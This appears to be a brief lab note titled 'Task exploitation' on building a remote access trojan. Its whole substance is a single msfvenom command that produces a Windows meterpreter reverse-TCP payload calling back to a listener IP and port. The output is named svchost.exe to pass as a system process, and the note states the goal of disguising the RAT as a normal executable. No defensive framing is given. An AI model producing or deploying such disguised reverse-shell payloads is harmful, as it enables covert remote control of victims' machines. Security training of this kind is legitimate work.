# Task exploitation


##Creating malicious payload (which is a malicious file -executable, web script, etc.) and listener


# Creating a RAT

Objective: Create a RAT disguised as a normal executable.



msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.17.67 LPORT=4444-f exe > svchost.exe

<img width="805" height="127" alt="image" src="https://github.com/user-attachments/assets/c8c3a781-5572-44b1-9c11-d8f9aaecc529" />




